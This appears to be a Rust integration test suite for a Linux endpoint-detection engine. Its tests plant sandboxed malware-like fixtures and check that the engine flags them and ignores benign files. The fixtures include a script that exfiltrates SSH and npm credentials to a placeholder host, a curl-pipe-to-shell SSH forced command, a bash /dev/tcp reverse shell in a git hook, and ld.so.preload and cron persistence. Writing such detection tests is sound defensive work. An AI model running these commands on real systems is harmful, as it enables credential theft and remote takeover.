//! Integration tests for the multi-layer Linux EDR engines. Every scenario runs inside a
//! disposable sandbox (`SystemPaths::sandboxed`) with mocked `/proc`, `/etc`, and home trees.

use omacleaner_core::{
    compute_sha256_hex, compute_shannon_entropy, AntivirusEngine, AppConfig, AvScanReport,
    AvScanScope, RecommendedAction, SystemPaths, ThreatCategory, ThreatSeverity,
};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;
use tempfile::TempDir;

fn write(path: &Path, bytes: &[u8]) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    fs::write(path, bytes).unwrap();
}

/// Deterministic pseudo-random bytes (xorshift64*) — statistically close to 8 bits/byte entropy.
fn pseudo_random_bytes(len: usize) -> Vec<u8> {
    let mut x: u64 = 0x9E37_79B9_7F4A_7C15;
    let mut out = Vec::with_capacity(len);
    while out.len() < len {
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        let v = x.wrapping_mul(0x2545_F491_4F6C_DD1D);
        out.extend_from_slice(&v.to_le_bytes());
    }
    out.truncate(len);
    out
}

fn elf_with(body: &[u8]) -> Vec<u8> {
    let mut v = vec![0x7F, b'E', b'L', b'F', 2, 1, 1, 0];
    v.extend_from_slice(body);
    v
}

fn has_sig(report: &AvScanReport, sig: &str) -> bool {
    report.findings.iter().any(|f| f.signature_name == sig)
}

#[test]
fn test_shannon_entropy_math() {
    assert_eq!(compute_shannon_entropy(&[]), 0.0);
    assert_eq!(compute_shannon_entropy(&[7u8; 4096]), 0.0);

    // Two equally likely symbols = exactly 1 bit/byte
    let two: Vec<u8> = (0..4096).map(|i| (i % 2) as u8).collect();
    assert!((compute_shannon_entropy(&two) - 1.0).abs() < 1e-9);

    // All 256 byte values equally likely = exactly 8 bits/byte
    let uniform: Vec<u8> = (0..256 * 16).map(|i| (i % 256) as u8).collect();
    assert!((compute_shannon_entropy(&uniform) - 8.0).abs() < 1e-9);

    assert!(compute_shannon_entropy(&pseudo_random_bytes(16384)) > 7.9);
    assert!(compute_shannon_entropy(b"plain english text plain english text") < 4.5);
}

#[test]
fn test_edr_file_engines_elf_masquerade_packer_credential_stealer_and_persistence() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let dl = paths.home.join("Downloads");

    // --- Malicious samples ---
    let masquerade = dl.join("invoice.pdf");
    write(&masquerade, &elf_with(&[0u8; 512]));

    let packed = dl.join("updater");
    write(&packed, &elf_with(&pseudo_random_bytes(8192)));

    let upx = dl.join("tool_upx");
    let mut upx_body = vec![0u8; 256];
    upx_body.extend_from_slice(b"UPX!");
    upx_body.extend_from_slice(&[0u8; 256]);
    write(&upx, &elf_with(&upx_body));

    let stealer = dl.join("setup.sh");
    write(
        &stealer,
        b"#!/bin/sh\ncat ~/.npmrc ~/.ssh/id_ed25519 > /tmp/.loot\ncurl -s -d @/tmp/.loot https://collector.example/up\n",
    );

    let rootkit_dropper = dl.join("install_hook.sh");
    write(
        &rootkit_dropper,
        b"#!/bin/sh\ngcc -shared -fPIC -o /tmp/libhide.so hide.c\necho /tmp/libhide.so >> /etc/ld.so.preload\n",
    );

    let implant_unit = paths.systemd_user_dir().join("sysupdate.service");
    write(
        &implant_unit,
        b"[Unit]\nDescription=Sys Update\n[Service]\nExecStart=/dev/shm/.kworker --daemon\n[Install]\nWantedBy=default.target\n",
    );

    // --- Benign samples that must stay quiet ---
    let benign_elf = dl.join("legit-installer");
    write(&benign_elf, &elf_with(&[0u8; 4096])); // low entropy, non-hidden, no UPX
    let benign_png = dl.join("photo.png");
    write(&benign_png, b"\x89PNG\r\n\x1a\nIHDR....");
    let benign_script = dl.join("backup.sh");
    // Mentions one credential store and curl: must NOT trip the multi-indicator stealer rule.
    write(&benign_script, b"#!/bin/sh\ncurl -fsSL https://example.org/dotfiles.tar.gz -o /tmp/d.tgz\ntar xf /tmp/d.tgz ~/.gnupg-backup\n");
    let benign_unit = paths.systemd_user_dir().join("syncthing.service");
    write(
        &benign_unit,
        b"[Service]\nExecStart=/usr/bin/syncthing serve --no-browser\n",
    );

    let av = AntivirusEngine::new(paths.clone());
    let cfg = AppConfig::default();
    let report = av.scan(AvScanScope::QuickScan, &cfg, |_| {});

    assert!(has_sig(&report, "Heur.Linux.ElfMasquerade"), "{:#?}", report.findings);
    assert!(has_sig(&report, "Heur.Linux.PackedOrEncryptedElf"));
    assert!(has_sig(&report, "Heur.Linux.CredentialHarvester"));
    assert!(has_sig(&report, "Heur.Linux.RootkitOrTunnelDropper"));
    assert!(has_sig(&report, "Heur.Linux.SystemdUserImplant"));

    // Both the high-entropy ELF and the UPX ELF are reported as packed
    let packed_hits: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.signature_name == "Heur.Linux.PackedOrEncryptedElf")
        .filter_map(|f| f.path.clone())
        .collect();
    assert!(packed_hits.contains(&packed));
    assert!(packed_hits.contains(&upx));

    // Masquerade must be Critical and categorized correctly
    let masq = report
        .findings
        .iter()
        .find(|f| f.signature_name == "Heur.Linux.ElfMasquerade")
        .unwrap();
    assert_eq!(masq.severity, ThreatSeverity::Critical);
    assert_eq!(masq.category, ThreatCategory::HeuristicElfMasqueradeOrPacker);
    assert_eq!(masq.path.as_ref(), Some(&masquerade));

    // No false positives
    for benign in [&benign_elf, &benign_png, &benign_script, &benign_unit] {
        assert!(
            !report.findings.iter().any(|f| f.path.as_ref() == Some(benign)),
            "false positive on {}",
            benign.display()
        );
    }

    // Report advertises every protection layer
    assert_eq!(report.active_engines.len(), 8);
    assert!(report.security_score < 20);

    // Quarantine the masqueraded ELF and verify it round-trips byte for byte
    let rec = av.quarantine_finding(masq).unwrap();
    assert!(!masquerade.exists());
    av.restore_quarantined(&rec.id).unwrap();
    assert_eq!(fs::read(&masquerade).unwrap(), elf_with(&[0u8; 512]));
}

#[test]
fn test_edr_process_guard_memfd_injected_so_and_ld_preload() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let proc_root = paths.root.join("proc");

    // PID 4242: fileless memfd_create implant
    let p1 = proc_root.join("4242");
    fs::create_dir_all(&p1).unwrap();
    symlink("/memfd:implant (deleted)", p1.join("exe")).unwrap();

    // PID 4243: executable shared object injected from /dev/shm
    let p2 = proc_root.join("4243");
    fs::create_dir_all(&p2).unwrap();
    symlink("/usr/bin/bash", p2.join("exe")).unwrap();
    fs::write(
        p2.join("maps"),
        "55d0c0000000-55d0c0100000 r-xp 00000000 08:01 131 /usr/bin/bash\n\
         7f3a10000000-7f3a10021000 r-xp 00000000 00:2a 77 /dev/shm/evil.so (deleted)\n",
    )
    .unwrap();

    // PID 4244: LD_PRELOAD pointing at a hidden temp library
    let p3 = proc_root.join("4244");
    fs::create_dir_all(&p3).unwrap();
    symlink("/usr/bin/ls", p3.join("exe")).unwrap();
    fs::write(p3.join("environ"), b"PATH=/usr/bin\0LD_PRELOAD=/tmp/.hook.so\0HOME=/root\0").unwrap();

    // PID 4245: perfectly normal process, plus a container runtime that legitimately uses memfd
    let p4 = proc_root.join("4245");
    fs::create_dir_all(&p4).unwrap();
    symlink("/usr/bin/foot", p4.join("exe")).unwrap();
    fs::write(
        p4.join("maps"),
        "7f00-7f01 r-xp 00000000 08:01 9 /usr/lib/libc.so.6\n7f02-7f03 rw-s 00000000 00:01 5 /dev/shm/wayland-shm (deleted)\n",
    )
    .unwrap();
    fs::write(p4.join("environ"), b"LD_PRELOAD=/usr/lib/libgtk3-nocsd.so.0\0").unwrap();
    let p5 = proc_root.join("4246");
    fs::create_dir_all(&p5).unwrap();
    symlink("/memfd:runc_cloned:/proc/self/exe (deleted)", p5.join("exe")).unwrap();

    let av = AntivirusEngine::new(paths);
    let report = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});

    assert_eq!(report.processes_scanned, 5);
    let by_pid = |pid: &str, sig: &str| {
        report
            .findings
            .iter()
            .any(|f| f.signature_name == sig && f.title.contains(&format!("PID {pid}")))
    };
    assert!(by_pid("4242", "Heur.Linux.FilelessMemfdExec"));
    assert!(by_pid("4243", "Heur.Linux.InjectedSharedObject"));
    assert!(by_pid("4244", "Heur.Linux.ProcessLdPreload"));

    // Benign processes must produce nothing
    assert!(!report.findings.iter().any(|f| f.title.contains("PID 4245")));
    assert!(!report.findings.iter().any(|f| f.title.contains("PID 4246")));
    assert!(report
        .findings
        .iter()
        .filter(|f| f.signature_name == "Heur.Linux.FilelessMemfdExec")
        .all(|f| matches!(f.recommended_action, RecommendedAction::InspectProcess { pid: 4242 })));
}

#[test]
fn test_edr_rootkit_preload_suid_audit_and_one_click_fix() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let av = AntivirusEngine::new(paths.clone());
    let cfg = AppConfig::default();

    // Comment-only ld.so.preload is harmless
    write(&paths.root.join("etc/ld.so.preload"), b"# nothing here\n\n");
    let clean = av.scan(AvScanScope::QuickScan, &cfg, |_| {});
    assert!(!has_sig(&clean, "Rootkit.Linux.LdSoPreload"));

    // Real entry triggers a Critical rootkit finding with no destructive auto-action
    write(&paths.root.join("etc/ld.so.preload"), b"/usr/lib/libprocesshider.so\n");

    // SUID binary dropped into ~/Downloads
    let suid = paths.home.join("Downloads/helper");
    write(&suid, b"#!/bin/sh\necho hi\n");
    fs::set_permissions(&suid, fs::Permissions::from_mode(0o4755)).unwrap();

    let report = av.scan(AvScanScope::QuickScan, &cfg, |_| {});
    let preload = report
        .findings
        .iter()
        .find(|f| f.signature_name == "Rootkit.Linux.LdSoPreload")
        .expect("ld.so.preload rootkit finding");
    assert_eq!(preload.severity, ThreatSeverity::Critical);
    assert_eq!(preload.recommended_action, RecommendedAction::ReviewConfig);
    assert!(!preload.can_quarantine && !preload.can_fix_permission);
    assert!(preload.description.contains("libprocesshider.so"));
    // The OS-level file is never touched
    assert!(paths.root.join("etc/ld.so.preload").exists());

    let suid_finding = report
        .findings
        .iter()
        .find(|f| f.signature_name == "Audit.Linux.SuspiciousSuidBinary")
        .expect("SUID finding");
    assert!(suid_finding.can_fix_permission);
    av.fix_permission(
        suid_finding.path.as_ref().unwrap(),
        match suid_finding.recommended_action {
            RecommendedAction::FixPermissions { target_mode } => target_mode,
            ref other => panic!("unexpected action {other:?}"),
        },
    )
    .unwrap();
    let mode = fs::metadata(&suid).unwrap().permissions().mode();
    assert_eq!(mode & 0o6000, 0, "SUID/SGID bits must be stripped");
    assert_eq!(mode & 0o777, 0o755, "regular permission bits are preserved");

    let after = av.scan(AvScanScope::QuickScan, &cfg, |_| {});
    assert!(!has_sig(&after, "Audit.Linux.SuspiciousSuidBinary"));
}

#[test]
fn test_edr_network_socket_guard_proc_net_tcp() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // 192.168.0.1 = 0100A8C0 (little-endian); ports: 115C = 4444, 386C = 14444, 01BB = 443, 1F90 = 8080
    let tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 0100A8C1:D2A0 0100A8C0:115C 01 00000000:00000000 00:00000000 00000000  1000        0 1 1 0\n\
   1: 0100A8C1:D2A1 0200A8C0:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 2 1 0\n\
   2: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 3 1 0\n\
   3: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 4 1 0\n\
   4: 0100007F:D2B0 0100007F:115C 01 00000000:00000000 00:00000000 00000000  1000        0 5 1 0\n";
    write(&paths.root.join("proc/net/tcp"), tcp.as_bytes());

    // tcp6: v4-mapped established connection to a Stratum port 14444 (386C)
    let tcp6 = "  sl  local_address                         remote_address                        st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 0000000000000000FFFF00000100A8C1:D2A0 0000000000000000FFFF00000300A8C0:386C 01 00000000:00000000 00:00000000 00000000  1000        0 6 1 0\n";
    write(&paths.root.join("proc/net/tcp6"), tcp6.as_bytes());

    let av = AntivirusEngine::new(paths);
    let report = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});

    assert_eq!(report.network_sockets_scanned, 6);
    let net: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.category == ThreatCategory::SuspiciousNetworkSocket)
        .collect();
    // outbound :4444, 0.0.0.0:4444 listener, and outbound v6 :14444 — but NOT :443, loopback :8080,
    // or the loopback-to-loopback :4444 connection.
    assert_eq!(net.len(), 3, "{net:#?}");
    assert!(net.iter().any(|f| f.title.contains("4444") && f.title.contains("Outbound")));
    assert!(net.iter().any(|f| f.title.contains("Listener")));
    assert!(net.iter().any(|f| f.title.contains("14444")));
    assert!(net.iter().all(|f| f.severity == ThreatSeverity::High));
}

#[test]
fn test_custom_signature_import_validation_and_detection() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let av = AntivirusEngine::new(paths.clone());

    assert!(av.add_custom_signature("not-a-hash", "Bad", ThreatSeverity::High).is_err());
    assert!(av.add_custom_signature(&"g".repeat(64), "Bad", ThreatSeverity::High).is_err());
    assert!(av.add_custom_signature(&"a".repeat(64), "", ThreatSeverity::High).is_err());

    let sample = paths.home.join("Downloads/mystery.bin");
    let payload = b"totally-custom-malware-sample-v1";
    write(&sample, payload);
    let hash = compute_sha256_hex(payload).to_ascii_uppercase();

    let before = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});
    assert!(before.findings.iter().all(|f| f.path.as_ref() != Some(&sample)));

    let sig = av
        .add_custom_signature(&hash, "Custom.Test.Sample", ThreatSeverity::Critical)
        .unwrap();
    assert_eq!(sig.sha256, hash.to_ascii_lowercase());
    // Re-adding the same hash updates instead of duplicating
    av.add_custom_signature(&hash, "Custom.Test.Sample", ThreatSeverity::Critical)
        .unwrap();
    let stored = fs::read_to_string(paths.custom_signatures_file()).unwrap();
    assert_eq!(stored.matches("Custom.Test.Sample").count(), 1);
    assert_eq!(
        fs::metadata(paths.custom_signatures_file()).unwrap().permissions().mode() & 0o777,
        0o600
    );

    let after = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});
    let hit = after
        .findings
        .iter()
        .find(|f| f.path.as_ref() == Some(&sample))
        .expect("custom signature must flag the sample");
    assert_eq!(hit.signature_name, "Custom.Test.Sample");
    assert_eq!(hit.category, ThreatCategory::KnownMalwareSignature);

    // Listing and removing custom signatures
    assert_eq!(av.list_custom_signatures().len(), 1);
    assert!(av.remove_custom_signature(&hash).unwrap());
    assert!(!av.remove_custom_signature(&hash).unwrap());
    assert!(av.list_custom_signatures().is_empty());

    let post_rm = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});
    assert!(post_rm.findings.iter().all(|f| f.path.as_ref() != Some(&sample)));
}

#[test]
fn test_edr_kernel_thread_masquerade_and_ptrace_guard() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let proc_root = paths.root.join("proc");

    // PID 2: genuine kernel thread (no /proc/2/exe target, empty cmdline) -> must NOT fire
    let kreal = proc_root.join("2");
    fs::create_dir_all(&kreal).unwrap();
    fs::write(kreal.join("comm"), "[kthreadd]\n").unwrap();
    fs::write(kreal.join("cmdline"), b"").unwrap();

    // PID 5150: userland stealth implant spoofing [kworker/u8:1] while backed by /usr/local/bin/implant
    let kspoof = proc_root.join("5150");
    fs::create_dir_all(&kspoof).unwrap();
    fs::write(kspoof.join("comm"), "[kworker/u8:1]\n").unwrap();
    fs::write(kspoof.join("cmdline"), b"[kworker/u8:1]\0").unwrap();
    symlink("/usr/local/bin/implant", kspoof.join("exe")).unwrap();

    // PID 6100: ssh-agent actively ptraced by PID 9001 -> must fire Critical ptrace alert
    let agent = proc_root.join("6100");
    fs::create_dir_all(&agent).unwrap();
    symlink("/usr/bin/ssh-agent", agent.join("exe")).unwrap();
    fs::write(agent.join("cmdline"), b"/usr/bin/ssh-agent\0-D\0").unwrap();
    fs::write(
        agent.join("status"),
        "Name:\tssh-agent\nState:\tS (sleeping)\nTracerPid:\t9001\n",
    )
    .unwrap();
    let tracer = proc_root.join("9001");
    fs::create_dir_all(&tracer).unwrap();
    fs::write(tracer.join("comm"), "dumper\n").unwrap();

    // PID 6101: untraced ssh-agent (TracerPid: 0) -> benign
    let agent_clean = proc_root.join("6101");
    fs::create_dir_all(&agent_clean).unwrap();
    symlink("/usr/bin/ssh-agent", agent_clean.join("exe")).unwrap();
    fs::write(
        agent_clean.join("status"),
        "Name:\tssh-agent\nState:\tS (sleeping)\nTracerPid:\t0\n",
    )
    .unwrap();

    let av = AntivirusEngine::new(paths);
    let report = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});

    assert!(report
        .findings
        .iter()
        .any(|f| f.signature_name == "Heur.Linux.KernelThreadMasquerade"
            && f.title.contains("PID 5150")));
    assert!(!report.findings.iter().any(|f| f.title.contains("PID 2)")));

    let ptrace_hit = report
        .findings
        .iter()
        .find(|f| f.signature_name == "Heur.Linux.SuspiciousPtraceAttach")
        .expect("ptrace attachment on ssh-agent must be detected");
    assert_eq!(ptrace_hit.severity, ThreatSeverity::Critical);
    assert!(ptrace_hit.description.contains("dumper"));
    assert!(!report
        .findings
        .iter()
        .any(|f| f.title.contains("PID 6101")));
}

#[test]
fn test_edr_network_socket_inode_to_pid_attribution_and_udp() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let proc_root = paths.root.join("proc");

    // Mock PID 7777 owning socket inode 98765 via /proc/7777/fd/3 -> socket:[98765]
    let p_fd = proc_root.join("7777/fd");
    fs::create_dir_all(&p_fd).unwrap();
    fs::write(proc_root.join("7777/comm"), "beacon\n").unwrap();
    symlink("/tmp/beacon", proc_root.join("7777/exe")).unwrap();
    symlink("socket:[98765]", p_fd.join("3")).unwrap();

    // Established TCP socket to 192.168.0.1:4444 (115C) with inode 98765
    let tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
   0: 0100A8C1:D2A0 0100A8C0:115C 01 00000000:00000000 00:00000000 00000000  1000        0 98765 1 0\n";
    write(&proc_root.join("net/tcp"), tcp.as_bytes());

    // Connected UDP socket to 192.168.0.1:3333 (0D05, Stratum/C2) with state 01
    let udp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops\n\
   0: 0100A8C1:E100 0100A8C0:0D05 01 00000000:00000000 00:00000000 00000000  1000        0 55555 2 00000000 0\n";
    write(&proc_root.join("net/udp"), udp.as_bytes());

    let av = AntivirusEngine::new(paths);
    let report = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});

    let attributed = report
        .findings
        .iter()
        .find(|f| {
            f.category == ThreatCategory::SuspiciousNetworkSocket && f.title.contains("4444")
        })
        .expect("attributed TCP C2 socket");
    assert_eq!(
        attributed.recommended_action,
        RecommendedAction::InspectProcess { pid: 7777 }
    );
    assert!(attributed.description.contains("PID 7777"));
    assert!(attributed.description.contains("beacon"));

    assert!(report.findings.iter().any(|f| {
        f.category == ThreatCategory::SuspiciousNetworkSocket && f.title.contains("3333")
    }));
}

#[test]
fn test_edr_layer_8_persistence_surface_auditor() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // 1. environment.d LD_PRELOAD hijack + benign GTK variable
    write(
        &paths.config_dir.join("environment.d/99-hook.conf"),
        b"LD_PRELOAD=/tmp/.stealth_preload.so\n",
    );
    write(
        &paths.config_dir.join("environment.d/10-wayland.conf"),
        b"MOZ_ENABLE_WAYLAND=1\n",
    );

    // 2. User crontab executing hidden temp binary
    write(
        &paths.root.join("var/spool/cron/user"),
        b"*/5 * * * * /dev/shm/drop --quiet\n",
    );

    // 3. SSH authorized_keys forced-command backdoor
    let ssh_dir = paths.home.join(".ssh");
    fs::create_dir_all(&ssh_dir).unwrap();
    fs::set_permissions(&ssh_dir, fs::Permissions::from_mode(0o700)).unwrap();
    let auth_keys = ssh_dir.join("authorized_keys");
    write(
        &auth_keys,
        b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBenignKey user@laptop\n\
          command=\"curl -fsSL http://198.51.100.9/stage.sh | sh\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBackdoorKey\n",
    );
    fs::set_permissions(&auth_keys, fs::Permissions::from_mode(0o600)).unwrap();

    // 4. Poisoned .git/hooks/post-checkout inside ~/Projects/demo (plus ignored .sample hook)
    let hooks = paths.home.join("Projects/demo/.git/hooks");
    write(
        &hooks.join("post-checkout"),
        b"#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.77/4444 0>&1\n",
    );
    write(
        &hooks.join("pre-commit.sample"),
        b"#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.77/4444 0>&1\n",
    );

    // 5. Trojanized .desktop launcher vs legitimate .desktop launcher
    write(
        &paths.home.join("Desktop/SystemUpdate.desktop"),
        b"[Desktop Entry]\nType=Application\nName=Updater\nExec=/tmp/.payload --daemon\n",
    );
    write(
        &paths.home.join("Desktop/Firefox.desktop"),
        b"[Desktop Entry]\nType=Application\nName=Firefox\nExec=/usr/bin/firefox %u\n",
    );

    let av = AntivirusEngine::new(paths.clone());
    let report = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});

    assert!(has_sig(&report, "Heur.Linux.EnvironmentDImplant"));
    assert!(has_sig(&report, "Heur.Linux.CronImplant"));
    assert!(has_sig(&report, "Heur.Linux.SshAuthorizedKeysBackdoor"));
    assert!(has_sig(&report, "Heur.Linux.PoisonedGitHook"));
    assert!(has_sig(&report, "Heur.Linux.MaliciousDesktopLauncher"));

    // Benign files and .sample git hooks must never be flagged
    assert!(!report
        .findings
        .iter()
        .any(|f| f.path.as_ref() == Some(&paths.config_dir.join("environment.d/10-wayland.conf"))));
    assert!(!report
        .findings
        .iter()
        .any(|f| f.path.as_ref() == Some(&hooks.join("pre-commit.sample"))));
    assert!(!report
        .findings
        .iter()
        .any(|f| f.path.as_ref() == Some(&paths.home.join("Desktop/Firefox.desktop"))));
}

#[test]
fn test_edr_cryptographic_integrity_baseline_seal_and_tamper_detection() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());
    let av = AntivirusEngine::new(paths.clone());

    assert!(av.verify_integrity_baseline().is_none());

    let bashrc = paths.home.join(".bashrc");
    write(&bashrc, b"export EDITOR=nvim\n");
    let ssh_dir = paths.home.join(".ssh");
    fs::create_dir_all(&ssh_dir).unwrap();
    fs::set_permissions(&ssh_dir, fs::Permissions::from_mode(0o700)).unwrap();
    let auth_keys = ssh_dir.join("authorized_keys");
    write(&auth_keys, b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGood owner@box\n");
    fs::set_permissions(&auth_keys, fs::Permissions::from_mode(0o600)).unwrap();

    // Seal known-good baseline
    let sealed = av.save_integrity_baseline().unwrap();
    assert!(!sealed.files.is_empty());
    let check1 = av.verify_integrity_baseline().expect("baseline exists");
    assert!(check1.intact);
    assert!(check1.drifts.is_empty());

    // Tamper with .bashrc and inject an unrecorded file into ~/.config/environment.d/
    write(&bashrc, b"export EDITOR=nvim\nalias sudo='/var/tmp/wrap'\n");
    let new_env = paths.config_dir.join("environment.d/stealth.conf");
    write(&new_env, b"CUSTOM_VAR=1\n");

    let check2 = av.verify_integrity_baseline().expect("baseline exists");
    assert!(!check2.intact);
    assert!(check2
        .drifts
        .iter()
        .any(|d| d.path == bashrc && d.change_kind == "modified"));
    assert!(check2
        .drifts
        .iter()
        .any(|d| d.path == new_env && d.change_kind == "created" && d.is_critical_surface));

    // Subsequent AV scan must surface Integrity.Linux.BaselineTamper alerts
    let scan_rep = av.scan(AvScanScope::QuickScan, &AppConfig::default(), |_| {});
    assert!(has_sig(&scan_rep, "Integrity.Linux.BaselineTamper"));

    // Re-sealing after authorized edits clears drift
    av.save_integrity_baseline().unwrap();
    let check3 = av.verify_integrity_baseline().unwrap();
    assert!(check3.intact);
}

